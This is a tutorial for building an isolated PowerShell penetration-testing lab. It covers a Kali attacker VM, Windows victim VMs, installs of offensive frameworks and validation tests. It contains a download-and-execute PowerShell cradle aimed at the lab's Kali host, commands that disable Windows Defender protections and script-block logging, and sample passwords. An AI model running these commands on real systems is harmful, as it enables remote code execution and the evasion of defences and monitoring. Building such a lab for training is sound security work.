# 🛠️ Lab Environment Setup Guide

## 🏗️ Infrastructure Requirements

### Minimum Setup (Budget-Friendly)
- **Host Machine**: 8GB RAM, 4-core CPU, 100GB free space
- **Virtualization**: VMware Workstation/Player or VirtualBox
- **VMs Needed**: 2-3 virtual machines

### Recommended Setup (Optimal Performance)
- **Host Machine**: 16GB+ RAM, 6+ core CPU, 200GB+ free space
- **Virtualization**: VMware Workstation Pro or Hyper-V
- **VMs Needed**: 4-5 virtual machines

---

## 🖥️ Virtual Machine Specifications

### Attacker Machine (Kali Linux)
```
OS: Kali Linux 2024.x (latest)
RAM: 4GB minimum, 6GB recommended
CPU: 2 cores minimum
Disk: 40GB
Network: NAT + Host-Only adapter
```

**Required Tools Installation**:
```bash
# Update system
sudo apt update && sudo apt upgrade -y

# Install PowerShell Core
sudo apt install powershell -y

# Install Empire
sudo apt install powershell-empire -y

# Install additional tools
sudo apt install git curl wget netcat-traditional -y

# Clone required frameworks
git clone https://github.com/danielbohannon/Invoke-Obfuscation.git
git clone https://github.com/PowerShellMafia/PowerSploit.git
git clone https://github.com/samratashok/nishang.git
```

### Victim Machine 1 (Windows 10)
```
OS: Windows 10 Enterprise (Evaluation)
RAM: 4GB minimum
CPU: 2 cores
Disk: 40GB
Network: NAT + Host-Only adapter
Windows Defender: Enabled (Real-time protection ON)
```

### Victim Machine 2 (Windows 11)
```
OS: Windows 11 Enterprise (Evaluation)
RAM: 4GB minimum
CPU: 2 cores
Disk: 40GB
Network: NAT + Host-Only adapter
Windows Defender: Enabled (All features ON)
```

### Victim Machine 3 (Windows Server) [Optional]
```
OS: Windows Server 2019/2022 (Evaluation)
RAM: 4GB minimum
CPU: 2 cores
Disk: 40GB
Network: NAT + Host-Only adapter
Role: Domain Controller (for AD testing)
```

---

## 🌐 Network Configuration

### Network Topology
```
Internet
    |
[NAT Network] (10.0.2.0/24)
    |
Host-Only Network (192.168.56.0/24)
    |
├── Kali Linux (192.168.56.100)
├── Windows 10 (192.168.56.101)
├── Windows 11 (192.168.56.102)
└── Windows Server (192.168.56.103) [Optional]
```

### VMware Network Setup
1. **Edit > Virtual Network Editor**
2. **Add Network**: VMnet2 (Host-only)
3. **Subnet**: 192.168.56.0/24
4. **DHCP**: Disabled (use static IPs)

### VirtualBox Network Setup
1. **File > Host Network Manager**
2. **Create new network**: vboxnet0
3. **Configure**: 192.168.56.0/24
4. **DHCP Server**: Disabled

---

## 🔧 Windows Configuration

### Windows 10/11 Setup
```powershell
# Disable Windows Defender Cloud Protection (for testing only)
Set-MpPreference -SubmitSamplesConsent NeverSend
Set-MpPreference -MAPSReporting Disabled

# Enable PowerShell Script Execution (for testing)
Set-ExecutionPolicy -ExecutionPolicy Unrestricted -Scope LocalMachine

# Disable PowerShell Logging (for testing)
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging" /v EnableScriptBlockLogging /t REG_DWORD /d 0 /f

# Install useful tools
# Download and install: Notepad++, 7-Zip, Process Monitor
```

### Windows Server Setup (If using)
```powershell
# Install Active Directory Domain Services
Install-WindowsFeature -Name AD-Domain-Services -IncludeManagementTools

# Promote to Domain Controller
Install-ADDSForest -DomainName "lab.local" -SafeModeAdministratorPassword (ConvertTo-SecureString "P@ssw0rd123!" -AsPlainText -Force)

# Create test users
New-ADUser -Name "TestUser1" -SamAccountName "testuser1" -UserPrincipalName "testuser1@lab.local" -AccountPassword (ConvertTo-SecureString "Password123!" -AsPlainText -Force) -Enabled $true
```

---

## 📂 File Sharing Setup

### HTTP Server (Python)
```bash
# On Kali Linux
cd /home/kali/tools
python3 -m http.server 80
```

### SMB Server (Impacket)
```bash
# On Kali Linux
sudo impacket-smbserver share /home/kali/tools -smb2support
```

### PowerShell Web Server (Windows)
```powershell
# Simple HTTP server in PowerShell
$listener = New-Object System.Net.HttpListener
$listener.Prefixes.Add("http://+:8080/")
$listener.Start()
# Use with caution - basic implementation
```

---

## 🧪 Testing Connectivity

### From Kali to Windows
```bash
# Ping test
ping 192.168.56.101

# Port scan test
nmap -sn 192.168.56.0/24

# PowerShell test
pwsh -c "Test-NetConnection -ComputerName 192.168.56.101 -Port 445"
```

### From Windows to Kali
```powershell
# Test HTTP connectivity
Invoke-WebRequest -Uri "http://192.168.56.100" -UseBasicParsing

# Test PowerShell download
iex (New-Object Net.WebClient).DownloadString('http://192.168.56.100/test.ps1')
```

---

## 🔒 Security Considerations

### Lab Isolation
- **Always use isolated networks** - never connect to production networks
- **Snapshot VMs** before testing - easy rollback
- **Disable automatic updates** during testing
- **Document all changes** made to systems

### Legal and Ethical
- **Only test on systems you own** or have explicit permission
- **Keep all activities within the lab** environment
- **Secure your lab** from external access
- **Follow responsible disclosure** if you discover new techniques

---

## 📋 Pre-Flight Checklist

Before starting your penetration testing exercises:

### Network Connectivity
- [ ] All VMs can ping each other
- [ ] HTTP server accessible from Windows machines
- [ ] PowerShell can download from Kali
- [ ] No internet connectivity issues

### Tool Installation
- [ ] PowerShell Empire installed and working
- [ ] Invoke-Obfuscation imported successfully
- [ ] PowerSploit framework available
- [ ] Nishang scripts accessible
- [ ] Text editors and utilities installed

### Windows Configuration
- [ ] Windows Defender configured for testing
- [ ] PowerShell execution policy set
- [ ] Test user accounts created
- [ ] Logging configuration adjusted

### Documentation
- [ ] Lab environment documented
- [ ] IP addresses recorded
- [ ] Credentials documented securely
- [ ] Testing procedures outlined

---

## 🆘 Troubleshooting

### Common Issues

**PowerShell Won't Execute Scripts**
```powershell
# Check execution policy
Get-ExecutionPolicy
Set-ExecutionPolicy -ExecutionPolicy Bypass -Scope Process
```

**Network Connectivity Problems**
```bash
# Check VM network settings
# Ensure Host-Only adapter is connected
# Verify static IP configuration
```

**Windows Defender Blocks Everything**
```powershell
# Temporarily disable real-time protection
Set-MpPreference -DisableRealtimeMonitoring $true
# Re-enable after testing
Set-MpPreference -DisableRealtimeMonitoring $false
```

**Empire Won't Start**
```bash
# Check Empire installation
sudo powershell-empire server --help
# Check Python dependencies
pip3 install --upgrade powershell-empire
```

---

## 🎯 Validation Tests

Once your lab is set up, run these validation tests:

### Test 1: Basic Connectivity
```bash
# From Kali
nmap -sn 192.168.56.0/24
```

### Test 2: PowerShell Download
```powershell
# From Windows
iex (New-Object Net.WebClient).DownloadString('http://192.168.56.100:8000/test.txt')
```

### Test 3: Empire Connection
```bash
# Start Empire server
sudo powershell-empire server
# In another terminal
sudo powershell-empire client
```

### Test 4: Obfuscation Test
```powershell
# Import Invoke-Obfuscation
Import-Module ./Invoke-Obfuscation/Invoke-Obfuscation.psd1
Invoke-Obfuscation
```

---

**Your lab environment is ready when all validation tests pass! 🎉**
